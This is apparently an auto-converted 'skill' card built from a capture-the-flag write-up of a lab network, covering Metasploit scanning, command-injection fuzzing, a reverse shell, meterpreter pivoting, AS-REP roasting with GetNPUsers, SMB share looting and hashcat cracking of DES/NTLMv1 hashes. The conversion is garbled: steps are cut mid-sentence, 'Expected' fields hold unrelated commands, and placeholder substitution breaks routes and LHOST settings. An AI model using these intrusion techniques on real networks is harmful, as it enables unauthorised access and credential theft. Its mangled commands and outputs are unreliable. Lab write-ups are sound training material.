---
id: challenge-1-35-b099d2
name: 1/35
description: ================== Since this is an environment I need to move through I am going to use Metasploit
category: web
triggers: [1 35, xss, ctf 11]
tools: [nmap, ffuf, nikto, burpsuite, curl, wget, netcat, python, file, tshark, tcpdump, hashcat, john, openssl, docker, smbclient]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-b03e0c79ecfc
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# 1/35

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-b03e0c79ecfc.json` (`TECH-46464116C720BD8E`)
**Source validation:** `imported`

## When to use

- 1/35
- xss
- CTF 11

## Steps

### 1. | HADES {target_ip} |

================== Since this is an environment I need to move through I am going to use Metasploit

```bash
msfconsole
workspace -a Hades
workspace Hades
use auxiliary
/
scanner
/
portscan
/
tcp
set
-g RHOSTS {target_ip}
set
-g LHOST {target_ip}
run
```

**Expected:** db_nmap -sC -sV -O -A {target_ip}

### 2. C = US

The SSL Checker on the site shows this info as well METASPLOIT MODULE RESULTS More to help my familiarity with Metasploit

```bash
openssl s_client -connect {target_ip}
:
443
```

**Expected:** use auxiliary / scanner / http / ssl # REUSLTS {target_ip} : 443 - Subject : / C=US / ST=New York / L=New York City / O=Gigantic Hosting Limited / OU=IT / CN={target_ip} / emailAddress=it@gigantichosting.com [*] {target_ip} : 443 - Issuer : / C=US / ST=New York / L=New York City / O=Gigantic Hosting Limited / OU=IT / CN={target_ip} / emailAddress=it@gigantichosting.com [*] {target_ip} : 443 - Signature Alg : sha256WithRSAEncryption [*] {target_ip} : 443 - Public Key Size : 2048 bits [*] {target_

### 3. 1691 = SSL value returned for {target_ip}

Wordlist Resource RESOURCE: https://github.com/fuzzdb-project/fuzzdb During my Fuzz results from above I found a few values that were intriguing. This method proved to not work for this machine. The machine is not stable and fuzzing caused issues The values 127.1, 0, */*, and {target_ip} all returned the same results The below request value caused a 404 error name=0'||UTL_HTTP.REQUEST The below request returned a value I have not seen the response of as the web application stopped working correc

**Expected:** # This is the format for finding the injection. Jist a matter of finding the wordlist as I have not been able to make educated or blind successful guesses ffuf -X "POST" -w / usr / share / fuzzdb / attack / os-cmd-execution / Commands-Linux.txt -u https :// {target_ip} / ssltools / certificate.php -H 'Host: {target_ip}' -H 'Accept: text/html,application/xhtml+xml,application/ xml;q=0.9,*/*;q=0.8' -H 'Content-Length: 16' -H 'Referer: https://{target_ip}/services.html' -H 'Content- Type: applicati

### 4. 4/35

name=0@* [Status: 200, Size: 1731, Words: 201, Lines: 89] I was not getting any results returned which of course most likely means there is some filtering going on. This means guess and check. I was able to find certain characters were eliminated by adding them after the name parmater. If a character was not removed it would still exist. For example... name={target_ip}; Returns the same results as if it was just {target_ip} name={target_ip} would not return a result After gaining a reverse shell

**Expected:** # Start Apache web server on attack machine systemctl start apache2 systemctl status apache2 ... # Start tcpdump to watch for the packet communication tcpdump -i tun0

### 5. {target_ip} is the nameserver in /etc/resolv.conf

There was once an established connection from {target_ip}:50594 We are going to want to use this machine as a pivot to find other machines. We first need to create a route so all traffic destined for the {target_ip}/24 (I did /16 just in case) network are sent through the session.

**Expected:** # Background your meterpreter session if you havent already background ... # Add the route to the target slocal subnet route add {target_ip} {target_ip} 5 route add {target_ip} {target_ip} 5 route add 192.168.3 {target_ip} 5 ... # If you dont know anything about networking you can alos use metasploits autoroute module use multi / manage / autoroute set SESSION 5 set NETMASK {target_ip} # or of course {target_ip} ... # Perform a ping sweep use auxiliary / scanner / portscan / tcp set RHOSTS {targ

### 6. PORT STATE SERVICE

80/tcp open http 443/tcp open https 445/tcp open microsoft-ds 5985/tcp open wsman The dnshostname appears to be dnsHostName: dc1.htb.local. THis was thanks to an nmap enum script. ldap-rootdse.nse And so the runnig of the enum scripts began. I ran a brute force to obtain a user hash for.

**Expected:** proxychains nmap --script=ldap-rootdse.nse {target_ip} -Pn -p 389 -sT ... proxychains python / opt / ActiveDirectory / impacket / examples / GetNPUsers.py HTB / -usersfile / usr / share / SecLists / Usernames / xato-net-10-million-usernames-dup.txt -format hashcat -dc-ip {target_ip}

### 7. DC1 SMB

The Users share looked interesting so I accessed that over SMB and obtained the second flag thanks Bob!

**Expected:** ProxyChains-3.1 ( http :// proxychains.sf.net ) ... Sharename Type Comment --------- ---- ------- ADMIN$ Disk Remote Admin C$ Disk Default share IPC$ IPC Remote IPC NETLOGON Disk Logon server share SYSVOL Disk Logon server share Users Disk SMB1 disabled -- no workgroup available

### 8. CONTENTS OF HASHES.TXT

Execute hashcat command Finally crack the last 4 characters I used the hash to enum the DEV machine a little more Next I created a couple Skeleton tickets using the hash I converted

**Expected:** DC957B6B58E0E326 : 68e44169f9a095f8 019B3B201DD3FED2 : 68e44169f9a095f8 ... # Issue the below command to crack the hashes. I run Kali so the location of my DES charsets are in /usr/ share/hashcat hashcat -m 14000 -a 3 -1 / usr / share / hashcat / charsets / DES_full.charset --hex-charset hashes.txt 68e44169f9a095f8 --force ... # If you computer cant handle cracking the hash use crack.sh ... / usr / lib / hashcat-utils / ct3_to_ntlm.bin 45B22014E8831FF5 2cec4d8ec94d099d # RESULTS de22 ... proxych

## Placeholders to review

`RHOSTS`, `LHOST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
